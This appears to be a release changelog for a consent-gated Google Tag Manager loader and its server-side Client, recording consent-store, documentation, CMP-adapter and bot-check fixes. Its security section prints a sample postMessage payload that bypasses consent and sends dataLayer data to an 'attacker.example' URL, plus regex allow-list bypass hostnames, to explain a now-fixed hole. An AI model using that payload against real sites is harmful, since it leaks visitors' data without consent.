  also when the attempts never left the browser (`xsend` returned nothing).
- **aGTM Inspector:** the Simulation tab's consent-store button clears that budget too, or
  it would have gone quiet after three clicks.

Side effect worth knowing: a consent decision (accept **or** deny) in a tab whose session
has expired now opens a new session record, without a page view behind it. The request is the same one `/aGTM.js`
already sends (`PRIVACY-DATAFLOW.md`, S3/S9). Takes effect with the next Client re-import.
`test/sgtm/consent-persist.test.js` and the retry-budget block in
`test/consent_store.test.js` pin both halves; each guard is caught by mutation.

### Documentation — four settings promised something the code does not do

No behaviour changes here, no bytes added to the library: `aGTM.min.js` is byte-identical
before and after. What changed is what the product *says about itself* in the places an
integrator reads before ticking a box — four claims that were wrong or, worse, quietly
inverted (F-167, F-168, F-170, F-172, F-173, F-174).

- **"Encrypt" was never encryption.** `aGTM.f.enc` is Base64 plus a Caesar shift whose
  offset is derived from the salt alone (`salt % 63 + 1`) — no key material, reversible by
  anyone holding the payload. The word "encrypt"/"encryption" appeared across the README,
  the developer and integrator guides, the roadmap and the sGTM Client UI, and the field
  names (`*_enc`, `*_salt` — "salt" being a cryptographic term) reinforced it. That is not
  a naming quibble: an integrator copies such a claim into their record of processing
  activities under Art. 32 GDPR. Every occurrence now says *obfuscation* and names the
  algorithm; the UI labels read "Obfuscate … (NOT encryption)". **The field names stay**
  for compatibility. A real crypto upgrade remains a v1.6+ topic.
- **`consent_store_enc` silently disables consent persistence.** The server has no
  decoder: `/aGTMconsent` answers an obfuscated body with `501` and stores nothing, and the
  only trace is a line in the container log — far from the checkbox you just ticked in good
  faith. Neither the field help nor the config tables mentioned this. They do now, and the
  example snippets in the developer guide no longer show the option switched **on**.
- **An empty "Consent Check Conditions" table was fail-open, and it was the delivered
  default** — with no row, `chelp()` passed for everybody and GTM loaded even after *Deny
  all*. The old placeholder read "otherwise no consent check will run", which reads like
  "nothing happens" rather than "everything loads". **That behaviour is gone as of the
  Breaking change above**; the texts described here were the first step, written while it
  was still the case. What remains valid is what the field help now teaches about filling
  the table: the type your CMP adapter really fills (a wrong type means GTM loads
  *never*), the exact string the CMP emits, never the essential/necessary category (many
  CMPs report it after *Deny all* — but see *naming the essential category is a valid
  setup* above: for an "essential service, once a decision exists" setup that entry is the
  correct one), one row per type — a second row of the same type silently overwrote the
  first, **also fixed since** (see *two rows of the same type* above) — and the acceptance
  test: click *Deny all*, `aGTM.d.consent.gtmConsent` must be `false` unless you
  deliberately run that essential-service setup.
- **"Load GTM even under server-side auto-denial" does nothing when unchecked — unless
  that table is filled.** The library recomputes the flag from the consent conditions, so
  with an empty table the switch has no effect. Its help said "Uncheck to block GTM
  entirely on auto-denial" without that condition. It now names the dependency, and points
  out that the table and the switch are an **AND over two different visitor populations**
  (a visitor who decided vs. a returning visitor with nothing on file), not two ways of
  doing the same thing. Since the Breaking change above, an empty table means no GTM
  either way — the switch still only bites once a real condition exists.

These texts were written as documentation only, before the behavioural questions behind
them were decided. The biggest one — should an empty table keep meaning "no gate"? — was
answered in the Breaking change above and the texts were rewritten accordingly. Two remain
open on purpose: duplicate rows of the same type still overwrite each other silently
(named in the help, not fixed), and consent is still persisted under the shared fingerprint
key when no cookie exists.

### Security — the iFrame Support tag passed control flags from any frame into `fire()`

The "aGTM iFrame Support" tag runs in the **top** frame and copied a foreign
`postMessage` key by key into the event it hands to `aGTM.f.fire()`. It checked the
origin hostname and a non-empty `event` name — nothing else. aGTM's own control flags
went straight through, and the hostname allow-list was **empty by default, which meant
"accept any http/https origin"**. So any embedded frame — an ad slot, a video embed, a
chat widget — and any injected script could send:

```js
{ event: 'evil', _noConsent: true, _noDLPush: true,
  _post: { url: 'https://attacker.example/collect' } }
```

Measured with **no consent given at all**: nothing appears in the dataLayer, and the top
origin sends a `POST` to the attacker's URL — carrying whatever dataLayer variables the
tag was configured to attach. `_noConsent` defeats the consent gate, `_post` picks the
recipient, `_noDLPush` hides the whole thing. The counterpart, `{event:'purchase',
eventModel:{a:1}}`, is the mirror image: `fire()` silently drops any event carrying
`eventModel` or a numeric `aGTMts`, so a foreign frame could suppress **every** event of
the page — a measurement blackout with no trace.

The v1.5 hardening of the handshake (F-33) secured the direction iFrame→top. This is the
other direction, and it was open.

**What changed in the tag:**

- **Control keys are skipped in the merge loop**, not neutralised afterwards: every key
  with a leading `_`, plus `aGTMts`, `aGTMparams`, `aGTMchk`, `aGTMdl`, `eventModel` and
  `__proto__`/`constructor`/`prototype`. A namespace rule rather than a list of four
  names, so a control flag added to the library later cannot quietly re-open the hole.
  Verified that the fields `iFrameFire` legitimately appends — `aGTM_source`, `ifEvCtr`,
  `ifEvCtr_<event>` — survive it; a blanket `aGTM` prefix filter on *keys* would have
  thrown them away.
- **`_noConsent` is the one exception, behind a new opt-in checkbox** ("Allow
  `_noConsent` from iFrames", **off by default**). Real aGTM iFrames do put that flag on
  the wire, and it is a documented way to send functional or legally required events, so
  removing it outright would have been a silent behaviour change for existing setups.
  Off by default is safe as shipped; the switch restores the old behaviour without a code
  change. `_post`/`_post_sent`/`_noDLPush` have no such case and are always stripped.
- **Event names reserved for the library are rejected** — `aGTM*`, `gtm.*`,
  `[av]DOMready`, `[av]PAGEready`: exactly the set `iFrameFire` routes locally, so it can
  never legitimately arrive by `postMessage`. `aGTM*` additionally bypasses the library's
  consent gate, and `gtm.*` would let a foreign frame fire the built-in GTM triggers. The
  check runs on the **final** name after prefixing, because the shipped default applies
  no prefix at all and because an Event Prefix starting with `aGTM` can create such a
  name in the first place.
- **Breaking: an empty hostname allow-list is fail-closed.** "Empty accepts everything"
  is not a default a security check can have. To keep the change diagnosable, the tag
  gets the `logging` permission back (removed in the F-42 sweep) and writes one console
  line — once per page, because this listener sees *every* `postMessage` on the page.
- **Regex allow-list entries are anchored** (`^(?:…)$`) before matching. `aGTM.f.rTest`
  is unanchored and is shared library code other callers depend on, so the anchoring
  happens in the tag. Measured before the fix, an entry `shop.example.com` also matched
  `shop.example.com.attacker.net` and `evilshop.example.com` — the allow-list let more
  through than it displayed, which is worse than no allow-list. Note that you still have
  to escape the dots yourself: even anchored, `shop.example.com` matches
  `shopXexample.com`. The field help now says so.
- **The additional event parameters are applied after the message**, so they actually
  overwrite it — as their own help text always claimed. Until now a foreign value won
  over a configured `traffic_type`/`user_id`. They cannot undo the checks either: a row
  named `event`, or one carrying a control-flag name, is skipped. **Note the remaining
  asymmetry:** the values read from the page's own dataLayer ("dataLayer Variables") are
  still set *before* the message and are therefore still overwritable by a foreign key of
  the same name. Whether that should change is a product decision, not a bug fix — if you
  put `user_id` in that table rather than in the additional parameters, a foreign frame
  can still replace it.
- Eleven new `___TESTS___` scenarios cover each of these, including a counter-guard that
  the legitimate `iFrameFire` fields still pass.

**What this does not fix**, and is deliberately out of scope here: an allow-listed frame
can still fire any non-reserved event with any payload — the allow-list is the trust
boundary, the content is not checked. The sender cannot be verified beyond its origin,
because `aGTM.f.evLstn` passes only `e.data` and `e.origin` to the handler; the sender
never reaches a template. (The opposite direction *does* verify it — `ifHSlisten` requires
`e.source === window.top`. That asymmetry needs a library change.) An event name listed in
`consent_events` also still triggers a consent re-read: control through the name, which no
key filter can catch.

The 2025 workspace export that used to sit in `gtm/` predated all of this **and** F-33; it is
replaced by `gtm/aGTM-container-template-web.json` (see "container templates" above).

### Fixed — the sGTM Client's "Use env Parameter" switch never did anything

The container table defines the column as `gtm_use`; the config builder read `v.gtm_env`,
a column that exists nowhere in the template. `env` was therefore never set and the GTM
container URL never carried the environment parameters, whatever the switch was set to.
Present since the column was introduced (2025-09-24) — so, unlike the `gtm_id_match`
defect below, this one is not a v1.5 regression: the switch has never worked, in any
version that had it.

The same blind spot ran through the tests. `container-select.test.js` asserted that `env`
was "carried through" using a fixture that invented a `gtm_env` column — a field nobody
can configure. It passed no matter what the Client did with the real one.

### Added — "URL Parameters": three fixed options, or a variable that carries the value

The repaired switch became a per-container choice (column renamed accordingly), and the
column accepts a **variable**:

| Option | Appended to the container URL |
|---|---|
| `no` (default) | nothing |
| `env from URL` | `gtm_auth`, `gtm_preview`, `gtm_cookies_win` from the request |
| `all from URL` | every query parameter except aGTM's own `id` and `c` |
| *a variable* | if it resolves to none of the three, **its value IS the parameter string** |

There is deliberately no second column for a custom value: one field carries both the
choice and, in that case, the value. A fixed string is a **Constant** variable holding
e.g. `&gtm_auth=ABC123xyz&gtm_preview=env-1`; a leading `?`/`&` is optional.

> **The scope narrowed, and the old help text promised more.** It used to say "all
> (env-)URL parameters that start with `gtm_`". `env from URL` now transfers exactly the
> three parameters GTM defines for environments. Anyone who relied on a further `gtm_*`
> parameter being forwarded should use `all from URL` instead.

Details that are decisions rather than mechanics:

- A resolved value is **refused whole** — and the reason logged — when it is no `k=v`
  parameter string (the empty-name case `&=value` was caught by the test, not by reading
  the guard), when it sets a parameter aGTM owns, or when it exceeds the budget. A renamed
  or failing variable would otherwise change which GTM environment a container loads
  without leaving a trace. Refusing means the **live** container loads, not that nothing
  happens.
- **`id`, `c` and `l` are refused on both paths.** `l` names the dataLayer, so a caller's
  copy would send GTM to an object nobody reads — a silent, error-free total outage of the
  measurement. Refusing it here means safety does not rest on how a given `/gtm.js`
  resolves duplicate parameters (googletagmanager.com honours the first occurrence —
  measured, never promised). A percent-escaped key (`%69d=`) is refused too: it would
  reach the receiving server decoded.
- **The three `env` parameters are an atomic set.** Over budget, none of them is applied:
  an environment request carrying `gtm_preview` without `gtm_auth` is not a partial
  success, it is one GTM answers with a stub — "too long" would silently become "GTM does
  not load".
- **In `all from URL` the env parameters are emitted first.** Order decides what survives
  the budget, and it used to be the order of the request URL: a landing page carrying
  `gclid`/`_gl`/`utm_*` ahead of `gtm_auth` could push out exactly the parameter the column
  exists for — GTM then fails to load for those visitors only, traffic-source dependent.
- **Log levels split the two kinds of problem.** Caller-driven events (repetition cap,
  length cap, `env` selected but absent from the request) are `debug`, because anyone can
  trigger them on every request by forwarding the page query; a value the *tenant*
  configured wrongly stays `warn` and would otherwise drown in them.
- An **empty** resolved value means "not configured" and is not an error. `''`/`undefined`/
  `null`/`false` is what an untouched row looks like, and appending something to rows
  nobody configured would be the opposite of a default.
- A parameter the caller repeated (`?a=1&a=2`) arrives as an array and is **reproduced in
  full, in order**. Dropping it would silently lose an env setting; taking "the first one"
  would invent a rule the caller never agreed to. Values are URL-encoded, so a parameter
  cannot smuggle in further parameters.
- Repetitions are capped at 10 and the whole string at 1000 characters. The cap bounds the
  **loop**, not just the output, and the budget is checked *before* appending, so a
  parameter is either fully present or absent — a URL cut in the middle of a parameter
  looks valid and is wrong.
- A row still carrying the old boolean `true` (the former "yes") keeps meaning the env
  parameters — an existing configuration does not change meaning, it starts working.

`all from URL` forwards whatever a caller puts in the URL into the address the page loads
GTM from. It is off by default and the field help says so.

> **Upgrade note — check the integration URLs, not just the table.** The switch was inert,
> so nothing that runs today changes by itself. A row is only affected if your
> **integration snippet** carries `gtm_auth`/`gtm_preview`, because the column pulls them
> from the request. If it does — for instance a copied preview URL that was harmless while
> the switch was dead — that environment is served to **all** visitors from the re-import
> on. A row still holding the old `yes` keeps its meaning and starts working.

### Fixed — the sGTM Client's "fire only the matching container" checkbox did nothing

`gtm_id_match` ("Fire only GTM container matching the ID in URL") survived the v1.5
single-session refactor as a field in the template UI, but the rewritten config builder
filtered the container table on `?id=` **unconditionally** and never read the flag. Two
things followed from that:

- The checkbox was inert, and its own help text ("If not checked, all of the following GTM
  Containers will be fired") described the opposite of what happened — a tenant with
  several containers only ever got the one named in the URL.
- A request **without** `?id=` matched nothing and produced an empty container list. The
  library was served and initialised, and then had nothing to inject. That is the silent
  version of "GTM does not load".

Restored to the v1.4 semantics: unchecked serves every configured container, checked
filters on `?id=`. Filtering with no `?id=` present is still nothing-matches — that is a
configuration mistake, so the Client now writes a warning instead of serving a library
that can never inject. `test/sgtm/container-select.test.js` covers all four combinations
plus the unchanged allowed-ID gate.

> **Upgrade note for existing v1.5 deployments:** if you configured several containers
> while the bug was live, you were getting exactly one of them. After the re-import you
> get all of them. Tick "Fire only GTM container matching the ID in URL" if that is not
> what you want.

### Fixed — the sGTM Client no longer answers without saying which version it is

The v1.4.3pre Client sent an `x-agtm-version` response header on `/aGTM.js`. The v1.5
single-session refactor dropped the call but kept the `const aGTMversion` declaration, so
the constant sat in both files unread — and `update-sgtm-template.js` never synced it,
which means a version bump would have moved the template's `displayName` while the
constant kept naming the previous release. That drift is not hypothetical: at the time
1.4.3pre shipped, the constant in this repository still read `1.4.2`. (In the repository's
own history the call was never correct either — it passed `setResponseHeader(aGTMversion)`
with a single argument, i.e. a header *name* and no value. Only the externally built
1.4.3pre had the working two-argument form.)

This surfaced while reconstructing which build a tenant was actually running: the
container serves the same URL for every version, the response carried no version
anywhere, and a Client typically runs untouched for months. The header is the only thing
that can answer the question from the outside.

- `x-agtm-version` is set on **every** `/aGTM.js` response, including both 403 paths — a
  blocked visitor is precisely the case where you want to know what blocked them — and on
  both `/aGTMconsent` responses, because a capture of a consent problem often contains only
  that exchange, and the 501 body ("consent_store_enc not supported server-side") is itself
  a statement about what this version can do.
- The served library declares `charset=utf-8` again. Without it a classic `<script src>`
  inherits the *document's* encoding, and the body embeds JSON — page URL, inline CMP code —
  that may be non-ASCII. v1.4.3pre sent it; the refactor dropped it.
- `./build.sh` now rewrites `const aGTMversion` in the template **and** the client source,
  and fails loudly if the line is missing from either. A stale value would make the header
  lie, which is worse than having no header.
- `test/sgtm/version-header.test.js` guards both halves: the header on all three response
  paths, and the constant matching `VERSION` in both files.

### Fixed — the sGTM Client wrote the server-side fingerprint into the user-ID cookie

Reported from the outside, reproduced against the real Client source. `/aGTM.js` wrote
whatever user ID it had resolved into the cookie — including the `F.*` fingerprint, which
is derived from IP + user agent + client hints + ASN/geo and is therefore **not
per-visitor**: two people behind the same NAT running the same browser produce the same
value. Without a cookie that collision stays transient, because the fingerprint carries a
rolling `YYYYMMDD`. Written into a cookie it froze for the full cookie lifetime (365 days
by default), and a second visitor could inherit the first one's identity **and** their
recorded consent decision.

The redesign notes had already named the format side of this and introduced the F→C
promote as the cure — but the promote only healed the consent path, while the GET path
kept producing the problem on every request. Two write sites were affected, not one: the
session path in `/aGTM.js` and the `cookieMode='consent'` branch of the `/aGTMconsent`
POST handler, which still carried the fingerprint whenever no promote had run (no Session
API configured, no explicit consent signal) or the promote had failed.

- **Neither site writes an `F.*` value any more.** The cookie guard is a whitelist: only a
  minted `C.*` may be written. That form is fixed by the api4sgtm contract, so unlike a
  fingerprint blacklist it cannot be widened by a configuration change.
- **The stable `C.*` is created at the moment consent is granted** — via `/promote` when a
  Session API is configured, and **minted locally by the Client when none is**. Both
  producers used to hang off the Session API, so without the local mint a deployment
  running the Client on its own would never have received a user-ID cookie again, and
  Cookie Mode / Cookie Lifetime would have quietly become dead options.
- **A visitor who has not answered the CMP now carries no user-ID cookie**, including
  under Cookie Mode "Always". Deliberate: "always" means *set the cookie regardless of
  consent*, not *freeze a shared fingerprint*.
- **A legacy `F.*` cookie is actively cleared** instead of being refreshed for another
  year — but not blindly. It stays when the Session API did not answer (an outage says
  nothing about this visitor, and deleting there would turn a service disruption into
  irreversible identity loss) and when a promote for it failed *transiently*. A promote
  refused for good (404 "no active session", 409) is not retried forever, because that
  would park the fingerprint in the browser indefinitely.
- Existing `C.*` cookies keep being written and refreshed as before. One related defect was
  fixed on the way: a non-positive Cookie Lifetime made `/aGTM.js` emit `max-age: 0` on a
  normal write, which is the delete instruction — such a configuration now yields a session
  cookie, matching what the consent handler always did.
- **`/aGTM.js` now answers with `Cache-Control: private, no-store`.** Its body inlines the
  visitor's session — uid, sid, and for a returning visitor their recorded consent — while
  the URL is identical for everyone. Removing the cookie writes made the response *more*
  cacheable, because a `Set-Cookie` header is what most shared caches treat as "do not
  store", so the guarantee now has to be stated rather than inherited.
- Cookie Mode / Cookie Delete field help and `sgtmClient/README.md` were corrected: they
  described the pre-fix behaviour and would have sent the next reader looking for a cookie
  that is no longer written.

Why no test caught it: the serve-path harness stubbed `setCookie` as a no-op, so the one
thing the Client writes into a browser was the one thing the suite could not observe. The
harness moved to `test/sgtm/client-harness.js` (shared rather than copied — two copies of
a sandbox contract drift) and now records cookie writes. The new
`test/sgtm/cookie-uid.test.js` pins the behaviour above. Every guard was mutated back out
individually — including the cache header, the outage gate, the retry distinction, the
limiter hardening and the local mint — and the suite catches all of them.

### Added — aGTM Inspector: which consent tool is running (works without aGTM)

The Consent tab gained an **"Erkanntes Consent-Tool"** card. Until now the panel could
only report which CMP adapter was *configured* (`aGTM.c.cmp`) — and for setups served by
the sGTM Client that field is empty by design, because the `consent_check` is injected
inline. The panel was therefore blind about the CMP in exactly the setup where naming it
helps most.

The detection reuses what the library already knows: the first guard of every
`cmp/cc_<name>.js` adapter is a "is this CMP present and usable" probe, so the signature
table in the new `devtools-extension/cmpdetect.js` is derived from our own adapters
rather than from outside knowledge. Notable properties:

- **Independent of aGTM.** It is its own read-only `eval`, not part of `reader.js`'s
  snapshot contract, so the card also renders on a page where aGTM never loaded.
- **Configured vs. detected.** With aGTM present, a mismatch is flagged — a
  `cmp: "cookiebot"` on a page running Usercentrics means the loaded `consent_check`
  probes a tool that isn't there, which is a classic "GTM never loads".
- **Confidence instead of claims.** A live JS API reads as *sicher*, a cookie/storage
  signature only as *wahrscheinlich*. `cc_sourcepoint` (only checks `__tcfapi`, which
  every IAB TCF CMP provides) and `cc_simple_cookie_regex_check` (a template with a
  freely configured cookie name) are deliberately never matched, and the card says so.
- **Data-minimal.** The probe collects existence / `typeof` only, never a cookie or
  storage **value** — it runs before any consent decision.
- **A platform consent API is not a CMP.** `Shopify.customerPrivacy` exists on every
  Shopify shop no matter which banner drives it, so it is ranked and rendered apart
  ("Consent-Schnittstelle der Plattform") instead of competing as a third hit.
- **A newer CMP version may ship the older one's API.** Usercentrics v3 publishes a
  `UC_UI` compatibility layer including `getServicesBaseInfo`, so `UC_UI` alone does not
  prove v2; the more specific `__ucCmp.cmpController` wins. Both points were found on a
  real shop (2026-08-03) where the first version of the card reported Usercentrics v2,
  v3 and Shopify side by side; verified against the live page, not assumed.

`test/devtools/cmpdetect.test.js` covers the matcher, the generated probe (including a
write-recording proxy for the read-only guarantee) and a **drift guard**: every
`cmp/cc_*.js` must be either matched or listed as undetectable with a reason, so a newly
added adapter cannot silently leave the panel blind. Mutation tests confirm the suite
catches a dead branch, an unwired poll, a missing card and a page write.

**What the card refuses to claim** — a detector that overstates is worse than none, so a
review round tightened every place where it could have misled:

- **Only a `strong` hit may contradict `aGTM.c.cmp`**, and only after the contradiction
  survives two consecutive polls. A cookie/storage signature is too generic to call a
  configuration wrong, and during page load a CMP script may simply not have run yet.
- **An adapter that can never be detected is never accused.** `cc_sourcepoint` and
  `cc_simple_cookie_regex_check` are in `UNDETECTABLE` by construction, so a comparison
  against them is impossible, not failed — the card says so instead of warning.
- **A failed probe says "Messung fehlgeschlagen"**, not "no CMP found". Those are
  different answers and only one of them is honest when the page threw at us.
- **Cookie/storage signatures are marked as post-decision.** Those artefacts appear only
  after the visitor answered the banner, so for them "nicht erkannt" does not mean "nicht
  vorhanden" — the opposite of what a JS-API signature implies.
- **A bare vendor global is not the tool.** `window.Cookiebot = {}` (a blocker
  placeholder, an aborted load) no longer reads as "sicher": the signatures now require
  the same discriminators the adapters check.
- `cc_cookie` is Orestbida CookieConsent's default cookie name, not something
  Magento-specific — that match is denied when the library's own API is visible and
  carries a caveat otherwise. `__cmp` (IAB TCF v1.1's standard global) dropped to
  `medium` for the same reason `cc_sourcepoint` is undetectable.
- The card states its **limits** where a reader sees them: only the top frame is probed,
  a page can set the probed names itself, and no cookie or storage **value** is taken out
  of the page (they are read to answer "does this key exist" — the earlier wording said
  they were not read at all, which was not literally true).

The Inspector is off the ES5/`build.sh` path; re-pack `aGTM-Inspector.zip` via
`scripts/pack-devtools-extension.sh`.

### Fixed — CMP: `cmp: "borlabs2"` never loaded GTM, not even with full consent

`cmp/cc_borlabs2.js` set `aGTM.d.consent.hasResponse = true` and then fell off the end
of the function, returning `undefined`. `aGTM.f.run_cc()` treats a falsy return as "no
consent available": it discarded the whole result, logged `m8`, and on `'update'`
restored its pre-check snapshot. So with `cmp: "borlabs2"` the GTM gate never opened —
regardless of what the visitor consented to — and the 500 ms init poll ran for the
lifetime of the page. Fail closed, so nothing leaked; the adapter was simply dead.

The comment above the line already said "Set response, run callback and return", and
`cc_borlabs3.js` (added later, same author) has both the `m2` log and the `return true`.
Both are now present in v2 as well. Found by the review round on the ppcm adapter, which
compared the new code against its neighbours. `test/cmp/borlabs2.test.js` covers the
return value, the log entry and the opened GTM gate; removing either line again turns
three tests red.

> Borlabs v2 users: this changes behaviour from "GTM never loads" to "GTM loads once
> consent matches your `gtmPurposes`/`gtmServices` requirement". For sGTM Client setups
> it takes effect with the next client re-import.

### Added — CMP: Complianz (WordPress), `cmp: "complianz"`

New consent check `cmp/cc_complianz.js` for the WordPress plugin Complianz
(*complianz-gdpr*), written against its banner script v7.5.5. Granted categories go into
`aGTM.d.consent.purposes` (`functional`, `preferences`, `statistics`, `marketing`),
services with an explicit per-service consent into `.services`. Available in the sGTM
Client's "Used CMP" list, in the configurator and recognised by the aGTM Inspector.

The obvious gate — `cmplz_has_consent()` — does not answer "was there a decision?": the
function takes a category and, called without one, reads the cookie `cmplz_undefined`,
which never exists. Under opt-in it is therefore `false` for every visitor, and GTM would
never load. The check uses the banner status instead (`cmplz_banner-status` =
`dismissed`), which Complianz writes on every banner answer. Under the `optout`/`other`
consent types no answer is required, mirroring Complianz's own reading of a missing
cookie — but only once Complianz has resolved the consent type: with GeoIP it arrives
asynchronously, and until `window.wp_consent_type` exists the check keeps waiting, so an
inline `optout` default can never open the gate for an opt-in visitor.

Complianz reports changes only as DOM events, so the check registers one listener as soon
as Complianz is present. It bundles the two events of one decision into a single run on
the final state (one consent-store POST, and the deny button sets the banner status
*before* the cookies), and branches on whether a decision was recorded — a first
decision runs `call_cc()` and starts the consent poll, any later one `run_cc('update')`.
That also covers "deny, then accept on the same page", which a branch on "GTM loaded"
would miss. No `consent_events` configuration is needed.

No decision is ever recorded where Complianz shows no banner — banner disabled in the
plugin, no banner configured for the visitor's consent type, speed-test user agents
(Lighthouse, GTmetrix, Pingdom) — so under opt-in GTM stays off there (fail-closed).

`test/cmp/complianz.test.js` covers 19 cases, 10 of them through the real
`call_cc()`/`run_cc()`/`inject()` and replaying the plugin's own order of cookie writes and
events. Mutation-checked: restoring the v1.0 listener, dropping the event bundling or the
GeoIP wait each turns tests red. Confirmed working on a live opt-in installation without
GeoIP (operator test, 2026-09-25).

### Added — CMP: PP Consent Manager (PixelPoint), `cmp: "ppcm"`

New consent check `cmp/cc_ppcm.js` for the PixelPoint Consent Manager
(`window.PPConsentManager`), written against its `filesVersion` 1.5.4. Granted
categories go into `aGTM.d.consent.purposes` (`ppcm-consent-category-<name>` cookies),
granted services into `.services` (`ppcm-consent-service-<name>`), so an integrator
gates on `gtmPurposes`.

The obvious implementation — "cookie exists, therefore consent" — is not correct for
this CMP. The cookie value is `<consentVersion>,<epoch-seconds>`, and the CMP's reader
honours a cookie only while its version field matches the site's current
`consentVersion`; it also treats a second field of `0` as not granted (a defensive
branch we mirror rather than a value the CMP is known to write). Bumping
`consentVersion` therefore voids every stored decision and re-opens the banner, while
a presence-only check would still report consent and load GTM against the CMP's own
verdict.

So the per-item verdict is delegated to the CMP's public
`hasConsentCategory()` / `hasConsentService()` (including its fallback that treats a
version-stale service as granted while `media` is granted). The cookies are used only
to *discover* which category/service names exist, because the CMP exposes no list.
That trades a rule that could drift and fail open for a dependency on the API's shape,
which fails closed — but silently, so the check logs its cookie scan once per page
(`m_ppcm_scan`: the prefix searched, how many cookies matched). No category *name* is
hardcoded, since the always-on category comes from the site's banner template and
appears as both `essential` and `essentials`.

Two consequences an integrator has to know about — both documented in
`cmp/README-cmp.md`: a **revoke deletes the cookies**, which by itself is
indistinguishable from "never answered", so within a page load the check remembers
that a decision was seen and reports a withdrawal as "decided, nothing granted"
instead of letting `run_cc()` restore the withdrawn consent; and **consent changes
after the first decision need a trigger** (`aGTM.f.run_cc('update')` from the CMP's
change hook, or a poll), because the built-in 2000 ms CMP poll only runs when
`consent_store_url` is set.

Names discovered from cookies are bounded to a plain slug charset and a maximum
number of entries: any script that can write a cookie on the domain could otherwise
put arbitrary text into `aGTM.d.consent`, the dataLayer and the consent store. The
charset excludes commas, which is what keeps the comma-wrapped consent string intact
(F-51) — hence no separate comma strip in this adapter. Output is sorted and
deduplicated so the same consent state always hashes the same (a reordered cookie jar
would otherwise look like a state change and emit a phantom update event plus POST).

In production since 2026-07-30 (operator report: deployed and working), which is the
one thing unit tests cannot establish — that the fixture assumptions hold against the
real CMP for a returning visitor with a stored decision.

`test/cmp/ppcm.test.js` covers 33 cases against a faithful port of the CMP's own
reader, plus two integration tests through the real `aGTM.f.run_cc()` that assert the
GTM gate opens on consent and closes again on revoke. Reviewed by two independent
agents (QA + adversarial) before release; their findings are in this entry.
Mutation-checked: 13 of 15 mutations turn the suite red, including presence-only
verdict, fail-open on a missing CMP object, hardcoded category name, removed revoke
memory, removed sort/dedupe, a loosened name charset, and a deleted Inspector log-map
entry. The two survivors are redundant defences (an inner `String()` guard covered by
the surrounding `try/catch`), not untested behaviour.

### Fixed — sGTM Client: the bot check let every bot through (F-127)

The response handler only parsed the body when the status was `2xx`:

```js
if (r.statusCode >= 200 && r.statusCode < 300 && r.body) { … if (o.isBot) bot = true; }
```

The filter service couples the HTTP status to the verdict — **403 when `isBot`, 200
otherwise**. So the one response that reports a bot is exactly the one the gate skipped:
the body was never read, `bot` stayed at its initial `false`, and the visitor was served
normally. Every detected bot passed.

The gate arrived with the v1.5 single-session refactor (`9d302d7`) and does not exist in
v1.4.2/v1.4.3pre, which parse the body whenever it is a non-empty string — those versions
block correctly. This is a v1.5-only regression, and since v1.5 is unreleased it has only
ever run in the setups already using the current client.

The gate is gone. `sendHttpGet` resolves for any completed response, so the verdict is now
read from the body regardless of status. `test/sgtm/botcheck.test.js` fails if it comes
back.

> **Live effect:** the bot check starts blocking again where it silently did nothing. Setups
> that grew used to the broken behaviour will see traffic drop by whatever the filter
> rejects. This lands with the next client re-import, not before.

### Added — sGTM Client: `Bot Check Mode` and an opt-out for publishing the verdict

Two new template fields, both only shown when the bot check is enabled.

**`Bot Check Mode`** (`block` by default, or `mark`). `mark` reports the verdict without
blocking anything. It exists because of an asymmetry the fix above creates: a blocked
visitor is *invisible*. No library, no `aGTM.d.bot`, no way to tell a correctly blocked bot
from a false positive — and a `/aGTM.js` answered with 403 also makes any page code that
calls `aGTM.f.fire(...)` unconditionally throw. Turning blocking back on for a site that
has been running without it is therefore worth measuring first: run `mark`, count
`aGTM.d.bot.isBot === true` in webGTM, then switch to `block`.

Only the literal `mark` disables blocking; anything else — unset field, macro garbage —
falls back to `block`, so a misconfiguration cannot silently switch the filter off.

**`Pass the verdict to the browser`** (on unless unchecked). `aGTM.d` is readable by every
script on the page and is written *before* any consent decision, so "filter server-side,
but don't publish the classification" has to be expressible. It defaults to on not for
backwards compatibility — nothing published this before, the whole passthrough is new in
this release — but because the verdict is the only thing that can be measured: under
`mark` a switched-off passthrough makes the check a paid no-op, which the Client now warns
about.

### Changed — hardening from the review round on the two entries above

- **A 5xx whose body happens to parse is no longer reported as a clean visitor.** `isBot`
  is only accepted as a real boolean; `{"error":"upstream down"}` now yields no verdict at
  all instead of `{isBot:false}`.
- **A filter outage is distinguishable from a clean result.** On a transport error the
  Client sets `band: 'unknown'`. Without it, a webGTM traffic-type variable would silently
  answer `'regular'` for 100% of traffic for as long as the outage lasted.
- **Forwarded strings are length-capped at 64 characters.** A whitelist of *keys* does not
  stop an existing key whose value the service later widens — a `primarySignal` refined
  from `asn_spam` to `asn_spam:AS55967/Baidu/76ip` would have carried exactly the detail
  that is stripped elsewhere.
- **The Session API counters are on the Sources API blacklist.** `fireSources()` runs after
  the counters are set and writes every non-meta field into the same object, so a Sources
  response carrying its own `created` would have overwritten the session record's value.
- **The signals loop no longer uses `for…of`.** The array duck-check accepts any object
  with a numeric `length` (the sandbox has no `Array.isArray`), which `for…of` rejects with
  a `TypeError` — and with no `try/catch` in the server sandbox that would have aborted the
  entire `/aGTM.js` response for every visitor.
- The verdict is held in a `const` container mutated by property rather than a rebound
  top-level `let`, matching the pattern already proven in this file.
- The Inspector's compliance report (Markdown and JSON) now carries the verdict — "flagged
  but passed" belongs in a written hand-off, not only in a live panel. It leads with a
  provenance line: the verdict describes **the machine that generated the report**, not the
  site's traffic. Without that, a consultant on a VPN turns an `asn_spam` line into what
  reads like a finding about the customer.

### Fixed — the two production log lines never reached production

Both new `warn` calls exist for one reason: an operator has to see them in a live
container. The vocabulary-drift alarm, and the line that records every bot seen
while the check runs in `mark` mode — which is the only complete record of that
phase, since the browser side depends on a consent-gated tag.

The template declared the `logging` permission with `environments: "debug"`, so
the sandbox turns every `logToConsole` in the serve path into a silent no-op
outside preview. The intent was in the code comment, the effect was in the
manifest, and nobody held the two against each other — until the promise had
already been written into the customer-facing field help. The same widening had
been done once before, for the DL-Repeat tag, for the same reason.

Scoped to `all` now, and a test parses the permissions block and asserts it, so
the promise is tied to a check rather than to a comment.

The rest of the fourth review round:

- **A vocabulary drift was loud on the server and green in the browser.** When
  `unknown` left the band whitelist it started arriving as `other`, and
  `botSummary` had no branch for that — so a service-sent `unknown`, which used
  to warn, quietly began to pass. There is a `drift` state now, for `band`,
  `primarySignal` and the per-signal values, and the health check reports it.
- **`reason` was validated through the prototype chain.** `reason: "toString"`
  came back truthy and put a multi-line native-code dump into the exported
  Markdown report. Explicit comparisons now — the neighbouring line already did
  it that way for `mode`, which is what made this a defect rather than a taste.
